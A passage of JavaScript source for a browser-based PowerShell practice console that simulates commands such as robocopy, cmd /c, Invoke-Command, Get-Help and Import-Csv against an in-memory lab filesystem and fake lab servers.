    if (b.sw('List')) return [['MachinePolicy', 'Undefined'], ['UserPolicy', 'Undefined'], ['Process', 'Undefined'], ['CurrentUser', 'Undefined'], ['LocalMachine', 'RemoteSigned']].map(function (s) { return { __type: 'PolicyScope', Scope: s[0], ExecutionPolicy: s[1] }; });
    return 'RemoteSigned';
  });
  def('hostname', 'Shows the computer name (an older program, not a cmdlet).', function () { return COMPUTER; }, { app: true });
  // ---- older programs (simulated) ----
  function argStrings(session, b) { return b.raw.map(function (a) { return a.name ? '-' + a.name : toStr(session.evalExpr(a.value)); }); }
  def('cmd', 'Runs an old Command Prompt command, like cmd /c move. (Simulated: move, copy and dir only.)', function (b) {
    var args = argStrings(this, b), self = this;
    if (!args.length || !/^\/c$/i.test(args[0])) throw new PSError('The practice console only runs cmd /c with move, copy or dir, like: cmd /c move C:\\Lab\\a.txt C:\\Lab\\Archive', 'unsupported');
    var sub = (args[1] || '').toLowerCase();
    if (sub === 'dir') { var dn = this.node(args[2] || this.cwd); if (!dn) return ['File Not Found']; return [' Directory of ' + dn.path, ''].concat(this.children(dn.path).map(function (c) { return fmtDate(c.mtime, 'MM/dd/yyyy  hh:mm tt') + '    ' + (c.type === 'dir' ? '<DIR>          ' : pad2(String(c.size !== undefined ? c.size : c.content.length), 14, true) + ' ') + self.leafOf(c.path); })); }
    if (sub !== 'move' && sub !== 'copy') throw new PSError('The practice console only runs cmd /c with move, copy or dir.', 'unsupported');
    var src = this.globNodes(args[2] || ''), destFull = this.resolvePath(args[3] || '.'), destN = this.fs[destFull.toLowerCase()];
    if (!src.length) return ['The system cannot find the file specified.'];
    src.forEach(function (n) { var target = destN && destN.type === 'dir' ? destFull + '\\' + self.leafOf(n.path) : destFull; copyNode(self, n, target, sub === 'move'); });
    this.lastExit = 0;
    return ['        ' + src.length + ' file(s) ' + (sub === 'move' ? 'moved' : 'copied') + '.'];
  }, { app: true });
  def('robocopy', 'Robust file copy for big jobs. (Simulated: /E, /MOV, /MIR, /L and /MINAGE.)', function (b) {
    var args = argStrings(this, b), self = this;
    if (args.length < 2) throw new PSError('robocopy needs a source and a destination folder, like: robocopy C:\\Lab\\Source C:\\Lab\\Archive /E');
    var src = this.resolvePath(args[0]), dst = this.resolvePath(args[1]);
    var files = [], opts = [];
    args.slice(2).forEach(function (a) { if (a.charAt(0) === '/') { var ci = a.indexOf(':'); opts.push(ci > 0 ? a.substr(0, ci).toUpperCase() + a.substr(ci) : a.toUpperCase()); } else files.push(a); });
    var has = function (o) { return opts.some(function (x) { return x === o || x.indexOf(o + ':') === 0; }); };
    var optVal = function (o) { var f = opts.filter(function (x) { return x.indexOf(o + ':') === 0; })[0]; return f ? f.substr(o.length + 1) : null; };
    var srcN = this.fs[src.toLowerCase()];
    var line = '-------------------------------------------------------------------------------';
    var out = [line, '   ROBOCOPY     ::     Robust File Copy for Windows   (simulated in the practice console)', line, '',
      '  Source : ' + src + '\\', '    Dest : ' + dst + '\\', '', '   Files : ' + (files.length ? files.join(' ') : '*.*'), '', ' Options : ' + (opts.length ? opts.join(' ') : '(none)') + (has('/R') ? '' : ' /R:1000000') + (has('/W') ? '' : ' /W:30'), '', line, ''];
    if (!srcN || srcN.type !== 'dir') { out.push('ERROR 2 (0x00000002) Accessing Source Directory ' + src + '\\', 'The system cannot find the file specified.'); this.lastExit = 16; return out; }
    var recurse = has('/E') || has('/S') || has('/MIR'), list = this.preview = false, listOnly = has('/L'), move = has('/MOV') || has('/MOVE');
    var minAge = optVal('/MINAGE'), cutoff = minAge ? Date.now() - Number(minAge) * 86400000 : null;
    var res = files.length ? files.map(wildToRe) : [/.*/];
    var copied = 0, skipped = 0, total = 0;
    var walk = function (dir, rel) {
      self.children(dir).forEach(function (c) {
        var name = self.leafOf(c.path);
        if (c.type === 'dir') { if (recurse) walk(c.path, rel + name + '\\'); return; }
        if (!res.some(function (r) { return r.test(name); })) return;
        if (cutoff && c.mtime.getTime() > cutoff) return;
        total++;
        var target = dst + '\\' + rel + name, ex = self.fs[target.toLowerCase()];
        if (ex && ex.type === 'file' && ex.content === c.content && (ex.size || 0) === (c.size || 0) && !move) { skipped++; return; }
        copied++;
        out.push('\t    New File  \t\t' + pad2(String(c.size !== undefined ? c.size : c.content.length), 8, true) + '\t' + rel + name);
        if (listOnly) return;
        var unc = /^\\\\/.test(dst), parts = (dst + '\\' + rel).replace(/\\$/, '').replace(/^\\\\/, '').split('\\'), acc = (unc ? '\\\\' : '') + parts[0];
        for (var i = 1; i < parts.length; i++) { acc += '\\' + parts[i]; if (!self.fs[acc.toLowerCase()]) self.fs[acc.toLowerCase()] = { type: 'dir', path: acc, mtime: new Date(), ctime: new Date() }; }
        copyNode(self, c, target, move);
      });
    };
    walk(src, '');
    var extras = 0;
    if (has('/MIR')) {
      var dpre = dst.toLowerCase() + '\\';
      Object.keys(self.fs).filter(function (k) { return k.indexOf(dpre) === 0 && self.fs[k].type === 'file'; }).forEach(function (k) {
        var relk = self.fs[k].path.substr(dst.length + 1);
        if (!self.fs[(src + '\\' + relk).toLowerCase()]) { extras++; out.push('\t*EXTRA File \t\t' + pad2(String(self.fs[k].size || self.fs[k].content.length), 8, true) + '\t' + relk); if (!listOnly) delete self.fs[k]; }
      });
    }
    out.push('', line, '', '               Total    Copied   Skipped  Mismatch    FAILED    Extras',
      '    Files : ' + [total, copied, skipped, 0, 0, extras].map(function (x) { return pad2(String(x), 9, true); }).join(' ').replace(/^\s+/, function (s) { return s; }));
    if (listOnly) out.push('', '   (/L was used: this was a list only. Nothing was copied.)');
    this.lastExit = (copied > 0 ? 1 : 0) + (extras > 0 ? 2 : 0);
    var logf = optVal('/LOG') || optVal('/LOG+');
    if (logf) { this.writeFile(logf, out.join('\r\n') + '\r\n', !!optVal('/LOG+')); if (!has('/TEE')) return [' Log File : ' + this.resolvePath(logf)]; }
    return out;
  }, { app: true });
  def('Test-Connection', 'Sends a ping to a computer.', function (b) {
    var self = this, names = toArr(b.get('ComputerName', 0)), out = [];
    names.forEach(function (n) {
      var ok = LAB_SERVERS.indexOf(toStr(n).toLowerCase()) >= 0;
      if (b.sw('Quiet')) { out.push(ok); return; }
      if (!ok) { self.nonTerm('Test-Connection : Testing connection to computer \'' + n + '\' failed: No such host is known', ctxFor(b)); return; }
      out.push({ __type: 'PSCustomObject', Source: COMPUTER, Destination: toStr(n).toUpperCase(), IPV4Address: ipOf(n) || ('10.10.20.' + (21 + LAB_SERVERS.indexOf(toStr(n).toLowerCase()))), Bytes: 32, 'Time(ms)': 1 });
    });
    return out;
  });
  def('Test-WSMan', 'Tests whether PowerShell remoting (WinRM) answers on a computer.', function (b) {
    var n = toStr(b.get('ComputerName', 0) || 'localhost');
    if (LAB_SERVERS.indexOf(n.toLowerCase()) < 0) throw new PSError('Test-WSMan : <f:WSManFault Code="2150859046"> WinRM cannot complete the operation. Verify that the specified computer name is valid, that the computer is accessible over the network, and that a firewall exception for the WinRM service is enabled.');
    return { __type: 'PSCustomObject', wsmid: 'http://schemas.dmtf.org/wbem/wsman/identity/1/wsmanidentity.xsd', ProtocolVersion: 'http://schemas.dmtf.org/wbem/wsman/1/wsman.xsd', ProductVendor: 'Microsoft Corporation', ProductVersion: 'OS: 0.0.0 SP: 0.0 Stack: 3.0' };
  });
  def('Invoke-Command', 'Runs commands on one or more computers. (Simulated: the lab servers answer, other names fail.)', function (b) {
    var sb = sbOf(b.get('ScriptBlock', 0), 'Invoke-Command'), self = this, out = [];
    var names = b.has('ComputerName') ? toArr(b.get('ComputerName')) : null;
    if (!names) { this._sbArgs = b.has('ArgumentList') ? toArr(b.get('ArgumentList')) : null; try { return this.execBody(sb.body); } finally { this._sbArgs = null; } }
    names.forEach(function (n) {
      var nm = toStr(n);
      if (LAB_SERVERS.indexOf(nm.toLowerCase()) < 0) { self.nonTerm('[' + nm + '] Connecting to remote server ' + nm + ' failed with the following error message : WinRM cannot process the request. The computer name could not be resolved.', { errorAction: ctxFor(b).errorAction, errorVariable: b.has('ErrorVariable') ? toStr(b.get('ErrorVariable')) : null, target: nm }); return; }
      var saved = self.vars, savedUsing = self.usingVars, remote = Object.create(saved), res;
      remote['env:computername'] = nm.toUpperCase();
      self.vars = remote; self.usingVars = saved;
      self._sbArgs = b.has('ArgumentList') ? toArr(b.get('ArgumentList')) : null;
      try { res = self.execBody(sb.body); } finally { self.vars = saved; self.usingVars = savedUsing; self._sbArgs = null; }
      res.forEach(function (r) {
        if (isObj(r) && !r.__hash) { var c = {}; for (var k in r) c[k] = r[k]; c.PSComputerName = nm; if (c.__selected) c.__selected = c.__selected.concat(['PSComputerName']); else if (c.__type === 'PSCustomObject' || !DEFAULT_PROPS[c.__type]) { c.__type = 'PSCustomObject'; } out.push(c); }
        else out.push(r);
      });
    });
    return out;
  });
  def('Measure-Command', 'Times how long a script block takes to run.', function (b) {
    var sb = sbOf(b.get('Expression', 0), 'Measure-Command');
    var t0 = Date.now(); var savedOut = this.out.length; this.execBody(sb.body); this.out.length = savedOut;
    var ms = Date.now() - t0 + Math.round(Math.random() * 40 + 5);
    var ts = makeTimeSpan(ms); ts.Ticks = ms * 10000; return ts;
  });

  // ---- discovery ----
  def('Get-Command', 'Finds commands you can run.', function (b) {
    var name = b.get('Name', 0), noun = b.get('Noun'), verb = b.get('Verb'), list = [];
    Object.keys(COMMANDS).forEach(function (k) { var c = COMMANDS[k]; list.push({ __type: 'CommandInfo', CommandType: c.app ? 'Application' : 'Cmdlet', Name: c.app ? c.name + '.exe' : c.name, Version: c.app ? '10.0.20348.1' : '3.1.0.0', Source: c.app ? 'C:\\Windows\\system32\\' + c.name + '.exe' : (/item|content|path|location|childitem|service|process|computer|executionpolicy|psdrive|psprovider/i.test(c.noun) ? 'Microsoft.PowerShell.Management' : 'Microsoft.PowerShell.Utility'), Verb: c.app ? '' : c.verb, Noun: c.app ? '' : c.noun, __verb: c.verb, __noun: c.noun }); });
    ['robocopy', 'ipconfig', 'whoami', 'certutil', 'ping'].forEach(function (a) { list.push({ __type: 'CommandInfo', CommandType: 'Application', Name: a + '.exe', Version: '10.0.20348.1', Source: 'C:\\Windows\\system32\\' + a + '.exe', __verb: '', __noun: a }); });
    UNSUPPORTED.filter(function (u) { return /-/.test(u); }).forEach(function (u) { var nice = u.replace(/(^|-)([a-z])/g, function (m, d, c) { return d + c.toUpperCase(); }).replace('Pssession', 'PSSession').replace('Psremoting', 'PSRemoting').replace('Webrequest', 'WebRequest').replace('Restmethod', 'RestMethod').replace('Gridview', 'GridView').replace('Winevent', 'WinEvent').replace('Eventlog', 'EventLog').replace('Netipaddress', 'NetIPAddress').replace('Netconnection', 'NetConnection').replace('Windowsfeature', 'WindowsFeature').replace('Selfsignedcertificate', 'SelfSignedCertificate').replace('Executionpolicy', 'ExecutionPolicy').replace('Itemproperty', 'ItemProperty'); var m = /^([A-Za-z]+)-(.+)$/.exec(nice); if (!list.some(function (x) { return x.Name.toLowerCase() === u; })) list.push({ __type: 'CommandInfo', CommandType: 'Cmdlet', Name: nice, Version: '3.1.0.0', Source: 'Microsoft.PowerShell.Management', __verb: m[1], __noun: m[2] }); });
    var fns = this.functions || {};
    Object.keys(fns).forEach(function (k) { var f = fns[k], m = /^([A-Za-z]+)-(.+)$/.exec(f.name) || [null, '', f.name]; list = list.filter(function (x) { return x.Name.toLowerCase() !== k; }); list.push({ __type: 'CommandInfo', CommandType: 'Function', Name: f.name, Version: '', Source: '', Verb: m[1], Noun: m[2], __verb: m[1], __noun: m[2] }); });
    Object.keys(ALIASES).forEach(function (a) { if (a !== 'mkdir' && a !== 'md') list.push({ __type: 'CommandInfo', CommandType: 'Alias', Name: a + ' -> ' + ALIASES[a], Version: '', Source: '', __verb: '', __noun: '', __alias: a }); });
    if (name !== undefined) { var res = toArr(name).map(wildToRe); list = list.filter(function (c) { var n = c.__alias || c.Name.replace(/\.exe$/, ''); return res.some(function (r) { return r.test(n) || r.test(c.Name); }); }); if (!list.length) this.nonTerm("Get-Command : The term '" + toStr(name) + "' is not recognized as the name of a cmdlet, function, script file, or operable program."); }
    if (noun !== undefined) { var nr = wildToRe(noun); list = list.filter(function (c) { return c.CommandType !== 'Alias' && nr.test(c.__noun); }); }
    if (verb !== undefined) { var vr = wildToRe(verb); list = list.filter(function (c) { return c.CommandType !== 'Alias' && vr.test(c.__verb); }); }
    if (name === undefined && noun === undefined && verb === undefined) list = list.filter(function (c) { return c.CommandType !== 'Application'; });
    list.sort(function (a, c) { return a.Name.toLowerCase() < c.Name.toLowerCase() ? -1 : 1; });
    return list;
  });
  def('Get-Alias', 'Lists aliases: short names for commands.', function (b) {
    var name = b.get('Name', 0), def2 = b.get('Definition'), list = Object.keys(ALIASES).filter(function (a) { return a !== 'mkdir'; }).map(function (a) { return { __type: 'Alias', CommandType: 'Alias', Name: a, DisplayName: a + ' -> ' + ALIASES[a], Definition: ALIASES[a], ResolvedCommandName: ALIASES[a], Version: '', Source: '', __alias: a, __def: ALIASES[a] }; });
    if (name !== undefined) { var r = toArr(name).map(wildToRe); list = list.filter(function (x) { return r.some(function (rr) { return rr.test(x.__alias); }); }); if (!list.length) this.nonTerm("Get-Alias : This command cannot find a matching alias because an alias with the name '" + toStr(name) + "' does not exist."); }
    if (def2 !== undefined) { var dr = wildToRe(def2); list = list.filter(function (x) { return dr.test(x.__def); }); }
    return list.sort(function (a, c) { return a.__alias < c.__alias ? -1 : 1; });
  });
  def('Get-Verb', 'Lists the approved verbs for command names.', function () {
    var v = [['Add', 'a', 'Common'], ['Clear', 'cl', 'Common'], ['Copy', 'cp', 'Common'], ['Enter', 'et', 'Common'], ['Exit', 'ex', 'Common'], ['Find', 'fd', 'Common'], ['Format', 'f', 'Common'],
      ['Get', 'g', 'Common'], ['Move', 'm', 'Common'], ['New', 'n', 'Common'], ['Remove', 'r', 'Common'], ['Rename', 'rn', 'Common'], ['Select', 'sc', 'Common'], ['Set', 's', 'Common'],
      ['Show', 'sh', 'Common'], ['Test', 't', 'Diagnostic'], ['Measure', 'ms', 'Diagnostic'], ['Start', 'sa', 'Lifecycle'], ['Stop', 'sp', 'Lifecycle'], ['Restart', 'rt', 'Lifecycle'],
      ['Enable', 'e', 'Lifecycle'], ['Disable', 'd', 'Lifecycle'], ['Install', 'is', 'Lifecycle'], ['Invoke', 'i', 'Lifecycle'], ['Export', 'ep', 'Data'], ['Import', 'ip', 'Data'],
      ['ConvertTo', 'ct', 'Data'], ['ConvertFrom', 'cf', 'Data'], ['Out', 'o', 'Data'], ['Update', 'ud', 'Data'], ['Write', 'wr', 'Communications'], ['Send', 'sd', 'Communications'],
      ['Grant', 'gr', 'Security'], ['Protect', 'pt', 'Security'], ['Unblock', 'ul', 'Security']];
    return v.map(function (x) { return { __type: 'Verb', Verb: x[0], AliasPrefix: x[1], Group: x[2] }; });
  });
  var ABOUT = {
    about_wildcards: 'Wildcards are characters that stand for other characters.\n\n    *   Matches zero or more characters.     a*   matches apple, ant, a\n    ?   Matches exactly one character.       ?n   matches an, in, on\n    []  Matches a range or set.              [a-c]at matches bat, cat\n\n    Many cmdlets accept wildcards in names and paths:\n        Get-Service -Name W*\n        Get-ChildItem -Path C:\\Lab\\*.txt',
    about_comparison_operators: 'Comparison operators compare values and return True or False.\n\n    -eq  equal                -ne  not equal\n    -gt  greater than         -ge  greater than or equal\n    -lt  less than            -le  less than or equal\n    -like / -notlike          wildcard match\n    -match / -notmatch        regular expression match\n    -contains / -notcontains  a list holds a value\n    -in / -notin              a value is in a list\n\n    They ignore case unless you add c: -ceq, -clike, -cmatch.',
    about_pipelines: 'A pipeline is a series of commands joined by the | operator.\nEach command sends its output objects to the next one:\n\n    Get-Service | Where-Object Status -eq Stopped | Sort-Object Name\n\nPowerShell passes objects, not text, so each command can use the properties of what it receives.',
    about_variables: 'A variable stores a value. Names start with $.\n\n    $server = \'LAB-WEB01\'\n    $count  = 5\n\nUse Get-Variable to list them.'
  };
  var HELP_EXTRA = {
    'get-childitem': { syntax: 'Get-ChildItem [[-Path] <string[]>] [[-Filter] <string>] [-Include <string[]>] [-Exclude <string[]>] [-Recurse] [-Depth <uint32>] [-Force] [-Name] [-File] [-Directory] [-Hidden] [<CommonParameters>]', examples: ['Get-ChildItem -Path C:\\Lab', 'Get-ChildItem -Path C:\\Lab -Filter *.txt -Recurse', 'Get-ChildItem -Path C:\\Windows -Force   # include hidden files'], params: { recurse: 'Gets the items in the specified locations and in all child items of the locations.', force: 'Allows the cmdlet to get items that otherwise can\'t be accessed by the user, such as hidden or system files.', filter: 'Specifies a filter to qualify the Path parameter. The FileSystem provider supports wildcards here. Filters are more efficient than other parameters.' } },
    'get-service': { syntax: 'Get-Service [[-Name] <string[]>] [-ComputerName <string[]>] [-DependentServices] [-RequiredServices] [-Include <string[]>] [-Exclude <string[]>] [<CommonParameters>]', examples: ['Get-Service', 'Get-Service -Name Spooler', "Get-Service | Where-Object Status -eq 'Running'"], params: { name: 'Specifies the service names of services to be retrieved. Wildcards are permitted.' } },
    'stop-service': { syntax: 'Stop-Service [-Name] <string[]> [-Force] [-NoWait] [-PassThru] [-WhatIf] [-Confirm] [<CommonParameters>]', examples: ['Stop-Service -Name Spooler -WhatIf', 'Get-Service -Name Spooler | Stop-Service'], params: { force: 'Forces the cmdlet to stop a service even if that service has dependent services.', whatif: 'Shows what would happen if the cmdlet runs. The cmdlet is not run.' } },
    'remove-item': { syntax: 'Remove-Item [-Path] <string[]> [-Filter <string>] [-Include <string[]>] [-Exclude <string[]>] [-Recurse] [-Force] [-WhatIf] [-Confirm] [<CommonParameters>]', examples: ['Remove-Item -Path C:\\Lab\\test.txt', 'Remove-Item -Path C:\\Lab\\Logs\\* -WhatIf'], params: { recurse: 'Indicates that this cmdlet deletes the items in the specified locations and in all child items of the locations.', force: 'Forces the cmdlet to remove items that can\'t otherwise be changed, such as hidden or read-only files.' } },
    'get-process': { syntax: 'Get-Process [[-Name] <string[]>] [-ComputerName <string[]>] [-Module] [-FileVersionInfo] [<CommonParameters>]', examples: ['Get-Process', 'Get-Process -Name svchost', 'Get-Process | Sort-Object CPU -Descending | Select-Object -First 5'] },
    'get-help': { syntax: 'Get-Help [[-Name] <string>] [-Full] [-Examples] [-Parameter <string>] [-Online] [-ShowWindow] [<CommonParameters>]', examples: ['Get-Help Get-Service', 'Get-Help Get-Service -Examples', 'Get-Help about_Wildcards'] },
    'restart-computer': { syntax: 'Restart-Computer [[-ComputerName] <string[]>] [-Wait] [-Timeout <int>] [-For <WaitForServiceTypes>] [-Force] [-WhatIf] [-Confirm] [<CommonParameters>]', examples: ['Restart-Computer -ComputerName LAB-WEB02 -Wait -For PowerShell'], params: { wait: 'Indicates that this cmdlet suppresses the PowerShell prompt and blocks the pipeline until all of the computers have restarted.' } }
  };

  // Full parameter lists for a few cmdlets, so Get-Help -Parameter can say when a parameter doesn't exist.
  var KNOWN_PARAMS = {
    'get-service': 'name displayname computername dependentservices requiredservices include exclude inputobject',
    'set-service': 'name displayname description startuptype status inputobject computername passthru whatif confirm',
    'get-netipaddress': 'ipaddress interfaceindex interfacealias addressfamily type prefixlength prefixorigin suffixorigin addressstate validlifetime preferredlifetime skipassource associatedipinterface policystore includeallcompartments cimsession throttlelimit asjob',
    'get-childitem': 'path literalpath filter include exclude recurse depth force name attributes directory file hidden readonly system',
    'get-process': 'name id inputobject computername module fileversioninfo includeusername',
    'get-item': 'path literalpath filter include exclude force credential stream',
    'test-netconnection': 'computername port commontcpport traceroute hops informationlevel diagnoserouting constrainsourceaddress constraininterface',
    'get-ciminstance': 'classname filter property namespace computername cimsession query querydialect keyonly shallow resourceuri operationtimeoutsec inputobject',
    'remove-item': 'path literalpath filter include exclude recurse force credential stream whatif confirm',
    'stop-service': 'name displayname inputobject force nowait include exclude passthru whatif confirm'
  };
  Object.keys(KNOWN_PARAMS).forEach(function (k) { KNOWN_PARAMS[k] = KNOWN_PARAMS[k].split(' '); });
  def('Get-Help', 'Shows help for a command or concept.', function (b) {
    var name = b.get('Name', 0);
    if (name === undefined) return 'TOPIC\n    Windows PowerShell Help System\n\nSHORT DESCRIPTION\n    Displays help about Windows PowerShell cmdlets and concepts.\n\n    Get-Help <CmdletName>     e.g.  Get-Help Get-Process\n    Get-Help <TopicName>      e.g.  Get-Help about_Wildcards\n    Get-Help <CmdletName> -Examples';
    var n = toStr(name), ln = n.toLowerCase();
    if (this.functions && this.functions[ln]) return this.functionHelp(this.functions[ln], b);
    if (ABOUT[ln]) return 'TOPIC\n    ' + n + '\n\n' + ABOUT[ln];
    if (/^about_/.test(ln)) return 'The practice console only has a few about topics: ' + Object.keys(ABOUT).join(', ') + '. Read ' + n + ' with Get-Help on your lab machine.';
    if (/[*?]/.test(n)) { var re = wildToRe(n); var hits = Object.keys(COMMANDS).filter(function (k) { return re.test(k); }).map(function (k) { return { __type: 'PSCustomObject', Name: COMMANDS[k].name, Category: 'Cmdlet', Synopsis: COMMANDS[k].synopsis }; }); Object.keys(ABOUT).forEach(function (a) { if (re.test(a)) hits.push({ __type: 'PSCustomObject', Name: a, Category: 'HelpFile', Synopsis: '' }); }); return hits; }
    if (/\.ps1$/i.test(n)) return scriptHelp(this, n, b);
    if (ALIASES[ln]) { ln = ALIASES[ln].toLowerCase(); }
    if (!COMMANDS[ln] && UNSUPPORTED.indexOf(ln) < 0 && !/-/.test(ln)) {
      var found = Object.keys(COMMANDS).filter(function (k) { return k.indexOf(ln) >= 0 || COMMANDS[k].synopsis.toLowerCase().indexOf(ln) >= 0; })
        .map(function (k) { return { __type: 'PSCustomObject', Name: COMMANDS[k].name, Category: 'Cmdlet', Synopsis: COMMANDS[k].synopsis }; });
      UNSUPPORTED.filter(function (u) { return u.indexOf(ln) >= 0 && /-/.test(u); }).forEach(function (u) { found.push({ __type: 'PSCustomObject', Name: u.replace(/(^|-)([a-z])/g, function (m, d, ch) { return d + ch.toUpperCase(); }), Category: 'Cmdlet', Synopsis: '(available on your lab machine)' }); });
      if (found.length) return found;
    }
    var c = COMMANDS[ln], extra = HELP_EXTRA[ln] || {};
    var realName = c ? c.name : (UNSUPPORTED.indexOf(ln) >= 0 ? n : null);
    if (!realName) throw new PSError("Get-Help : Get-Help could not find " + n + " in a help file in this session.");
    if (b.has('Parameter')) {
      var pn = toStr(b.get('Parameter')).toLowerCase();
      var known = KNOWN_PARAMS[ln];
      if (known && known.indexOf(pn) < 0 && !/[*?]/.test(pn)) throw new PSError('Get-Help : No parameter matches criteria ' + toStr(b.get('Parameter')) + '.');
      var txt = extra.params && extra.params[pn] ? extra.params[pn] : '(Detailed parameter help is available with Get-Help on your lab machine.)';
      return '\n-' + toStr(b.get('Parameter')) + '\n    ' + txt + '\n';
    }
    var lines = ['', 'NAME', '    ' + realName, '', 'SYNOPSIS', '    ' + (c ? c.synopsis : 'See Get-Help on your lab machine.'), ''];
    if (extra.syntax) lines.push('', 'SYNTAX', '    ' + extra.syntax, '');
    var ex = extra.examples || (c && c.examples) || [];
    if (b.sw('Examples') || b.sw('Full') || b.sw('Detailed')) {
      ex.forEach(function (e, i) { lines.push('    -------------------------- Example ' + (i + 1) + ' --------------------------', '', '    PS C:\\> ' + e, ''); });
      if (!ex.length) lines.push('    (Examples for this command are available with Get-Help on your lab machine.)');
    } else {
      lines.push('REMARKS', '    To see the examples, type: "get-help ' + realName + ' -examples".', '    For more information, type: "get-help ' + realName + ' -detailed".', '    For technical information, type: "get-help ' + realName + ' -full".');
    }
    lines.push('', '    (Practice console: help here is shortened. Your lab machine has the full text.)');
    return lines.join('\n');
  });
  function scriptHelp(session, path, b) {
    var nd = session.node(path);
    if (!nd) throw new PSError("Get-Help : Get-Help could not find " + path + " in a help file in this session.");
    var m = /^\s*(?:#[^\n]*\n\s*)*<#([\s\S]*?)#>/.exec(nd.content);
    var syn = '';
    try {
      var prog = new Parser(tokenize(nd.content || '')).parseProgram(), li = 0, at2 = [];
      while (li < prog.length && prog[li].t === 'cmdletbinding') { at2 = at2.concat(prog[li].attrs); li++; }
      if (li < prog.length && prog[li].t === 'param') {
        var h = session.functionHelp({ name: nd.path, attrs: at2, params: prog[li].params });
        var sm = /SYNTAX\n([\s\S]*?)\nALIASES/.exec(h); if (sm) syn = 'SYNTAX\n' + sm[1].replace(/\s+$/, '') + '\n\n';
      }
    } catch (e0) { syn = ''; }
    if (!m || !/^\s*\.[A-Z]/m.test(m[1])) return '\nNAME\n    ' + nd.path + '\n\n' + syn + 'REMARKS\n    This script has no comment-based help block at the top, so Get-Help can only show its name' + (syn ? ' and parameters.' : '.') + '\n';
    var secs = {}, order = [], cur = null;
    m[1].split('\n').forEach(function (line) {
      var k = /^\s*\.([A-Za-z]+)\s*(.*)$/.exec(line);
      if (k) { cur = k[1].toUpperCase() + (k[2] ? ' ' + k[2] : ''); if (!secs[cur]) { secs[cur] = []; order.push(cur); } return; }
      if (cur) secs[cur].push(line.replace(/^\s{0,4}/, ''));
    });
    var body = function (k) { return secs[k].join('\n').replace(/^\s*\n|\s+$/g, '').split('\n').map(function (l) { return '    ' + l; }).join('\n'); };
    var out = ['', 'NAME', '    ' + nd.path, ''];
    if (secs.SYNOPSIS) out.push('SYNOPSIS', body('SYNOPSIS'), '');
    if (syn) out.push(syn.replace(/\n+$/, ''), '');
    var exKeys = order.filter(function (k) { return k === 'EXAMPLE'; });
    var examples = []; order.forEach(function (k) { if (/^EXAMPLE/.test(k)) examples.push(k); });
    if (b.sw('Examples')) {
      var lines = [], ex = 0;
      m[1].split(/^\s*\.EXAMPLE\s*$/m).slice(1).forEach(function (chunk) { ex++; lines.push('    -------------------------- EXAMPLE ' + ex + ' --------------------------', ''); chunk.split(/^\s*\.[A-Z]+/m)[0].replace(/^\s*\n|\s+$/g, '').split('\n').forEach(function (l) { lines.push('    ' + l.trim()); }); lines.push(''); });
      return out.concat(lines).join('\n');
    }
    if (secs.DESCRIPTION) out.push('DESCRIPTION', body('DESCRIPTION'), '');
    if (b.sw('Full') || b.sw('Detailed')) {
      order.forEach(function (k) { if (k !== 'SYNOPSIS' && k !== 'DESCRIPTION') out.push(k.replace(/^EXAMPLE$/, 'EXAMPLE'), body(k), ''); });
    } else {
      out.push('REMARKS', '    To see the examples, type: "get-help ' + path + ' -examples".', '    For more information, type: "get-help ' + path + ' -full".');
    }
    return out.join('\n');
  }
  def('Get-Variable', 'Lists variables.', function (b) {
    var self = this, name = b.get('Name', 0);
    var list = Object.keys(this.vars).filter(function (k) { return k.indexOf('env:') !== 0 && k !== '_'; }).map(function (k) { return { __type: 'PSCustomObject', Name: k, Value: self.vars[k] }; });
    if (name !== undefined) { var re = wildToRe(name); list = list.filter(function (v) { return re.test(v.Name); }); }
    return list;
  });

  // ---- data ----
  function toCsv(objs, includeType) {
    objs = objs.filter(function (o) { return o !== null && o !== undefined; });
    if (!objs.length) return [];
    if (objs[0].__formatted) throw new PSError('The objects you sent are formatting instructions from Format-Table or Format-List, not data. Use Select-Object instead of Format-Table before exporting.');
    var props = isObj(objs[0]) ? (objs[0].__selected || propKeys(objs[0])) : ['Length'];
    var q = function (v) { return '"' + cellStr(v).replace(/"/g, '""') + '"'; };
    var lines = [];
    if (includeType) lines.push('#TYPE ' + typeName(objs[0]));
    lines.push(props.map(function (p) { return '"' + p + '"'; }).join(','));
    objs.forEach(function (o) { lines.push(props.map(function (p) { return q(isObj(o) ? getProp(o, p) : (p === 'Length' ? toStr(o).length : '')); }).join(',')); });
    return lines;
  }
  def('Export-Csv', 'Saves objects to a CSV file.', function (b, input) {
    needInput(input, 'Export-Csv');
    var path = b.get('Path', 0); if (path === undefined) throw new PSError('Export-Csv needs a -Path.');
    if (input.length && input[0] && input[0].__formatted) throw new PSError('Export-Csv received formatting data from Format-Table or Format-List, so the file would be full of junk. (Real PowerShell writes the junk without complaint.) Put Select-Object before Export-Csv instead, and keep Format-* last.');
    this.writeFile(path, toCsv(input, !b.sw('NoTypeInformation')).join('\r\n') + '\r\n', b.sw('Append'));
    return [];
  });
  def('ConvertTo-Csv', 'Turns objects into CSV text.', function (b, input) { needInput(input, 'ConvertTo-Csv'); return toCsv(input, !b.sw('NoTypeInformation')); });
  function parseCsvLines(lines, delim, header) {
    delim = delim || ',';
    lines = lines.filter(function (l) { return l.trim() !== '' && l.indexOf('#TYPE') !== 0; });
    if (!lines.length) return [];
    var split = function (l) { var out = [], cur = '', q = false; for (var i = 0; i < l.length; i++) { var c = l[i]; if (q) { if (c === '"' && l[i + 1] === '"') { cur += '"'; i++; } else if (c === '"') q = false; else cur += c; } else if (c === '"') q = true; else if (c === delim) { out.push(cur); cur = ''; } else cur += c; } out.push(cur); return out; };
    var head = header ? header : split(lines[0]), body = header ? lines : lines.slice(1);
    return body.map(function (l) { var vals = split(l), o = { __type: 'PSCustomObject' }; head.forEach(function (h, i) { o[h] = vals[i] === undefined ? null : vals[i]; }); return o; });
  }
  function csvOpts(b) { var d = b.has('Delimiter') ? toStr(b.get('Delimiter')) : (b.sw('UseCulture') ? ',' : ','); if (/^`t$/.test(d) || d === '\t') d = '\t'; return { delim: d.charAt(0) || ',', header: b.has('Header') ? toArr(b.get('Header')).map(toStr) : null }; }
  def('Import-Csv', 'Reads a CSV file back into objects. Every value comes back as text.', function (b, input) {
    var ip = b.get('Path', 0); if (ip === undefined && input && input.length) { var f0 = flat(input)[0]; ip = f0 && f0.FullName ? f0.FullName : toStr(f0); }
    if (ip === undefined) throw new PSError('Import-Csv needs a -Path, like: Import-Csv -Path C:\\Lab\\servers.csv');
    var n = this.node(ip); if (!n) throw new PSError("Import-Csv : Could not find file '" + this.resolvePath(ip) + "'.");
    var co = csvOpts(b); return parseCsvLines(n.content.replace(/\r\n/g, '\n').split('\n'), co.delim, co.header);
  });
